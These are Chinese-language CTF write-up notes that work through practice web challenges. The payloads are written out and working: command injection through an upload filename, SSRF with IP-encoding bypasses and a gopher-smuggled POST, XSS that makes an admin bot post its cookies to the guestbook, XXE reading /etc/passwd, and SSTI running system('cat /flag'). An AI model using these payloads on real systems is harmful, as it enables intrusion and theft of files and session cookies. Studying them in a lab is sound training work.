- `file`：Linux 里的命令，用来识别文件类型
- `uploads/a.jpg`：它要检测的文件路径
- `2>&1`：把错误输出也合并到正常输出里，方便程序一起拿到结果
```

`exec($command, $details, $status);`

```text
表示：

- 执行刚才那条系统命令
- 把命令输出按行存进 $details
- 把命令退出码存进 $status
```

比如执行后可能得到：`file uploads/a.jpg 2>&1` 输出：  
`uploads/a.jpg: JPEG image data`

那么：  
$details 里就是这行文字  
$status 一般是 `0`，表示命令执行成功

问题在于它直接把：$uploadedName,拼进 shell 命令里，而且**没有做转义**。

如果你把文件名改成：`x;id;#.jpg`,那么整条命令就变成：  
`file uploads/x;id;#.jpg 2>&1` shell 会这样理解：  
先执行：`file uploads/x` 再执行：`id`  
`#` 后面的内容当注释忽略掉：`.jpg 2>&1` 所以攻击者就把自己的命令塞进去了。  
这段代码本来是想“检测上传文件类型”，但因为它把文件名直接拼进系统命令里执行，就变成了：  
文件名可控 → 命令字符串可控 → 命令注入

**再看最终读源码的 payload**

```text
x;cat${IFS}${PWD%${PWD#?}}var${PWD%${PWD#?}}www${PWD%${PWD#?}}html${PWD%${PWD#?}}pigeon_cat.php;#.jpg
```

它的目标是把这条命令执行出来：`cat /var/www/html/pigeon_cat.php`  
`

- `x` 随便写的假文件名，给前面的 `file uploads/x` 用。
    
- ; 结束原来的 `file` 命令，开始执行你的命令。
    
- `cat` 读取文件内容。
    
- `${IFS}` Shell 里的分隔符，默认可以当“空格”用。
    

所以：`cat${IFS}xxx` 等价于：`cat xxx`

`${PWD%${PWD#?}}` 这一段会得到 `/` 原因是如果当前目录是：`/var/www/html`  
那么：

- `${PWD#?}` 去掉第一个字符，得到 `var/www/html`
- `${PWD%${PWD#?}}` 再把这个后缀从原串里去掉，只剩第一个字符 `/`

所以这串：`${PWD%${PWD#?}}var${PWD%${PWD#?}}www${PWD%${PWD#?}}html${PWD%${PWD#?}}pigeon_cat.php`  
最后展开后就是：`/var/www/html/pigeon_cat.php`

`;#.jpg` 这里有两个作用：

- `;` 结束 `cat` 命令
- `#` 注释掉后面的 `.jpg 2>&1`

但注意 `.jpg` 还是必须保留在文件名里，因为 PHP 前面会检查：

```bash
$extension = strtolower(pathinfo($uploadedName, PATHINFO_EXTENSION));
if ($extension !== 'jpg') ...
```

所以：

- 对 PHP 来说，这个文件名后缀是 `jpg`，校验通过
- 对 Shell 来说，`#` 后面的 `.jpg` 被注释，不参与执行

**最后整条命令展开后其实是**

```text
file uploads/x;
cat /var/www/html/pigeon_cat.php;
#.jpg 2>&1
```

真正有效执行的是：

```text
file uploads/x
cat /var/www/html/pigeon_cat.php
```

最后bp payload:

```text
POST /index.php HTTP/1.1
Host: docker.qingcen.net:40514
Cache-Control: max-age=0
Accept-Language: zh-CN,zh;q=0.9
Origin: http://docker.qingcen.net:40514
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarywldPKNo6WP5GsXuN
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://docker.qingcen.net:40514/index.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=d092bdfee2e04fce14c3b0e13f547bd0
Connection: keep-alive
Content-Length: 956

------WebKitFormBoundarywldPKNo6WP5GsXuN
Content-Disposition: form-data; name="photo"; filename="x;cat${IFS}${PWD%${PWD#?}}var${PWD%${PWD#?}}www${PWD%${PWD#?}}html${PWD%${PWD#?}}pigeon_cat.php;#.jpg"
Content-Type: image/jpeg

ÿØÿà
```

最后返回

```text
                   <pre class="report">uploads/x: cannot open `uploads/x&#039; (No such file or directory)
&lt;?php
// flag{7eb0a272-e823-4ac6-befa-656706c0ddb3}</pre>
```

## >>EZSSRF

### 常见payload

```payload
http://2130706433:9001/
http://0x7f000001:9001/
http://017700000001:9001/
http://127.1:9001/
http://127.0.1:9001/
http://[::1]:9001/
http://0:9001/          （0 等价于 0.0.0.0）
```

f12提示：`<!-- vip用户专用端口在8888~9999之间 -->`

应该只有找到端口号才能认证为vip，因此这里尝试直接爆破

在bp中抓取请求，注入载荷，类型选择**数值**，将范围改成8888-9999

根据长度判断返回，最后锁定端口`9001`的长度明显不同，输入后提示可以访问`/admin`，flag就在`/admin/flag`中

### >>EZSSRF_1

用127.0.0.1直接显示ip被阻拦了，尝试绕过：

http://0x7f000001:9001/ --十六进制
http://2130706433:9001/ --十进制

还有：
http://127.1:9001

还是9001，同上

### >>EZSSRF_2

使用分段式hex绕过

```payload
http://0x7f.0.0.1:9001
```

### >>EZSSRF_3

本题支持伪协议

```payload
file:///flag.txt
```

#### >>EZSSRF_4

有上传图片的窗口,而且提示了:

```text
**Supported Protocols:**

HTTP, HTTPS, FTP, Gopher, and File protocols are supported for remote image fetching.
```

尝试使用伪协议读取:
```html
file:///var/www/html/flag.php
```
发现存在文件`flag.php`,抓包查看,得到源码
```php
<?php
error_reporting(0);

$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];

if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}

class ImageProcessor {
    private $flag = null;
    
    public function __construct() {
        $this->flag = getenv('FLAG');
    }
    
    public function getFlag() {
        return $this->flag;
    }
}

$processor = new ImageProcessor();

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    header('Content-Type: text/plain; charset=utf-8');
    echo file_get_contents(__FILE__);
    exit;
}

$response = ['status' => 'error', 'message' => 'Invalid request'];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    if (isset($data['action'])) {
        switch ($data['action']) {
            case 'get_flag':
                $response = [
                    'status' => 'success',
                    'flag' => $processor->getFlag()
                ];
                break;
                
            default:
                $response = ['error' => 'Unknown action'];
        }
    }
}

header('Content-Type: application/json');
echo json_encode($response, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES);
?>
```
分析:
```php
$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];

if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}
```
限制了只能从服务器访问,且是不可伪造的

当我们直接访问`/flag.php`时,返回:
```json
{"error":"Access denied"}
```

关键部分:
```php

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    if (isset($data['action'])) {
        switch ($data['action']) {
            case 'get_flag':
                $response = [
                    'status' => 'success',
                    'flag' => $processor->getFlag()
                ];
                break;
                
            default:
                $response = ['error' => 'Unknown action'];
        }
    }
}
```

会检测方法:`POST`以及json body中的内容:`{"action":"get_flag"}`

也就是说,我们需要能够从127.0.0.1这个地址post一个json数组,才能使得源码中的`response`能够得到flag的值,并且echo出来

这里允许使用`gopher`协议,`gopher`允许直接发送一个裸TCP.过程如下:

Gopher 没有改 REMOTE_ADDR，而是让连接真的来自 127.0.0.1

整个链条是这样的：

1. 你（外网 IP）向靶场发一个普通请求，参数是 `image_url=gopher://127.0.0.1:80/_...`。
    
2. 靶场服务器收到后，由**它自己**去解析这个 URL 并建立 TCP 连接。发起连接的进程在靶场机器上，所以对端 socket 的源地址就是 `127.0.0.1`。
    
3. `flag.php` 收到请求时，Web 服务器从 TCP 连接里读出的 `REMOTE_ADDR` 就是 `127.0.0.1`——**这是真实的，不是伪造的**。
    
4. 白名单通过。

构造服务端请求:
```text
POST /flag.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/json
Content-Length: 21
Connection: close

{"action":"get_flag"}
```
然后转换为url：
```text
%50%4f%53%54%20%2f%66%6c%61%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0a%48%6f%73%74%3a%20%31%32%37%2e%30%2e%30%2e%31%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%73%6f%6e%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%32%31%0a%43%6f%6e%6e%65%63%74%69%6f%6e%3a%20%63%6c%6f%73%65%0a%0a%7b%22%61%63%74%69%6f%6e%22%3a%22%67%65%74%5f%66%6c%61%67%22%7d
```
然后通过gopher发送：
```text
gopher://127.0.0.1:80/_%50%4f%53%54%20%2f%66%6c%61%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0a%48%6f%73%74%3a%20%31%32%37%2e%30%2e%30%2e%31%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%73%6f%6e%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%32%31%0a%43%6f%6e%6e%65%63%74%69%6f%6e%3a%20%63%6c%6f%73%65%0a%0a%7b%22%61%63%74%69%6f%6e%22%3a%22%67%65%74%5f%66%6c%61%67%22%7d
```
截取得到：
```text
SFRUUC8xLjEgMjAwIE9LDQpEYXRlOiBUaHUsIDI5IE9jdCAyMDI2IDEyOjQ1OjUxIEdNVA0KU2VydmVyOiBBcGFjaGUvMi40LjY2IChEZWJpYW4pDQpYLVBvd2VyZWQtQnk6IFBIUC84LjIuMzANClgtQ29udGVudC1UeXBlLU9wdGlvbnM6IG5vc25pZmYNClgtRnJhbWUtT3B0aW9uczogU0FNRU9SSUdJTg0KWC1YU1MtUHJvdGVjdGlvbjogMTsgbW9kZT1ibG9jaw0KQ29udGVudC1MZW5ndGg6IDg1DQpDb25uZWN0aW9uOiBjbG9zZQ0KQ29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29uDQoNCnsKICAgICJzdGF0dXMiOiAic3VjY2VzcyIsCiAgICAiZmxhZyI6ICJmbGFnezE0ZTAyZjljLThiZWItNDdkZS05ODBiLTM3NzQxOTZhZDM3OH0iCn0=
```
解码即得到flag:
```flag
HTTP/1.1 200 OK
Date: Thu, 29 Oct 2026 12:45:51 GMT
Server: Apache/2.4.66 (Debian)
X-Powered-By: PHP/8.2.30
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
X-XSS-Protection: 1; mode=block
Content-Length: 85
Connection: close
Content-Type: application/json

{
    "status": "success",
    "flag": "flag{14e02f9c-8beb-47de-980b-3774196ad378}"
}
```

为什么用80端口?Web 服务器默认监听 **80 端口**（HTTP）。你用 Gopher 构造的是一个 **HTTP 请求**，要发给能理解 HTTP 协议的服务，所以端口必须对准 Web 服务器监听的端口。
## EZXXS

### >>EZXXS

绕了好久绕回来了

这里应该是尝试读取服务端的**cookie**，可以使用`document.cookie`抓取，但是改怎么**让服务器运行**呢？

在留言是抓包可以得到post的格式，同时题目中关键的一句：

>欢迎留下你的想法，留言将经**管理员审核**后公开展示。

也就是说，又一个bot会审核上传的留言，我们也就可以通过注入js代码，使得bot在服务器用同样的post方法上传留言

先抓包一个：

![Pasted image 20261008235633.png](../../../Pasted%20image%2020261008235633)
可以看到方法是post，url是/guestbook，以表单的形式上传，留言的内容是content

拟写payload：

```html
<script>
	fetch("/guestbook",{
		method:'POST',
		Content-Type:{'application/x-www-form-urlencoded'},
		body:'content='+encodeURIComponent(document.cookie)
	})
</script>
```
这里的encodeURIComponent()函数不是必须的，作用是转换一些特殊的字符为url形式（%xx）

退出后等待即可

### 知识点插入：表单

即上文提到的`Content-Type:{'application/x-www-form-urlencoded'},`

### >>EZXXS_1

尝试上题的payload提示又非法字符，于是尝试

常见标签
```常见标签
script
img
input 
svg
iframe
body
```

发现body居然被禁了，于是拼接绕过，得到：

```html
<svg onload="
	fetch('/guestbook',{method:'POST',
	headers:{'Content-Type':'application/x-www-form-urlencoded'},
	['bo'+'dy']:'content='+encodeURIComponent(document.cookie)})
">
```

其中`['bo'+'dy']`是计算属性名的方法,且只能在js中用
```js
['ale'+'rt'](1)          // alert(1)
['fe'+'tch']('/x')       // fetch('/x')
['docu'+'ment'].cookie   // document.cookie
['eva'+'l']('...')       // eval('...')
```

### >>EZXXS_2

这题把空格拦下来了

```html
<svg/onload=alert(0)>
```

或者：

```html
<svg/**/onload=alert(0)>
```

```html
<svg/onload="fetch('/guestbook',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},['bo'+'dy']:'content='+encodeURIComponent(document.cookie)})">
```

千万注意一个空格也不行

  
shipments

tracking_no,recipient,latest_status

## EZXXE

### EZXXE

如下：

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

### EZXXE_1

提示上传`svg`文件,什么是svg?

SVG 全称可缩放矢量图形，它本质上就是**用 XML 描述的图片**[](https://romanian.opswat.com/blog/svg-unveiled-understanding-xxe-vulnerabilities-and-defending-your-codebase?utm_content=298078350&utm_medium=social&utm_source=twitter&hss_channel=tw-45871934)。任何“查看”“渲染”“转换” SVG 的服务，底层都要调用 XML 解析器。如果解析器没有禁用外部实体，就会中 XXE[](https://blog.g5cybersecurity.com/xxe-attacks-in-svg-files/)。

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
	<!ENTITY xxe SYSTEM "file:///flag">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <desc>&xxe;</desc>
</svg>
```

确认是\<desc>:

```xml
<?xml version="1.0" ?>
<svg xmlns="https://www.w3.org/2000/svg">
	<desc>hello-ctf</desc>
</svg>
```

确实显示了hello-ctf

## EZJWT

### EZJWT

查看一下请求头，得到两个cookie：

```text
Set-Cookie: 
boot_id=fdcb7640370f3ec8; expires=Sat, 10-Oct-2026 18:06:46 GMT; Max-Age=3600
Set-Cookie:
auth_token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6Imd1ZXN0In0.2s6Ssv1pE5dLPJUWfaVI2apGc2nNC3jAhydYOrwOrMw; expires=Sat, 10-Oct-2026 18:06:46 GMT; Max-Age=3600
```

前两段解码得到：`{"typ":"JWT","alg":"HS256"}{"username":"guest","role":"guest"}`


## EZSSTI

### EZSSTI

先查询模板是哪一种：（[SSTI服务器端模板注入完全指南：原理、技巧与防御 | fyfhcgch](https://fyfhcgch.github.io/posts/ssti-template-injection-guide/#%E5%90%84%E6%A8%A1%E6%9D%BF%E5%BC%95%E6%93%8E%E6%B3%A8%E5%85%A5%E6%8A%80%E5%B7%A7)）

这里查到是`Ruby ERB`模板,输入`<%= 7*7 %>`


### EZSSTI_3

查询得到是`smarty`模板

直接输入`{system('cat /flag')}`即可 

### EZSSTI_4

上题加个{}即可

`{{system('cat /flag')}}`


### EZSSTI_5

从报错可以看到是`Twig`

这是1.x的命令执行链
`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}`

还有2.x和3.x的

`{{["cat /flag"]|filter("system")}}`

学习一下有关twig的东西：

**过滤器是什么？**

举个例子，本题输入`{{"hello"|upper}}`回显`HELLO`,其中`upper`就是一个**过滤器**,管道符将输入的数据交给过滤器处理,近似于**函数**的用法.

对象`_self`是**Twig当前模板对象**,其中一个属性是**对象env**.在对象中有两类成员:`属性(property)`以及`方法(method)`

**属性** 是值,能够存放数据
**方法** 是函数,能够被调用

在对象env中就有:

| **属性**（property） | `filters`、`functions`、`undefinedFilterCallback`              |
| ---------------- | ------------------------------------------------------------ |
| **方法**（method    | `getFilter()`、`registerUndefinedFilterCallback()`、`render()` |

而属性和方法可以使用`.`调用

**未完待续**


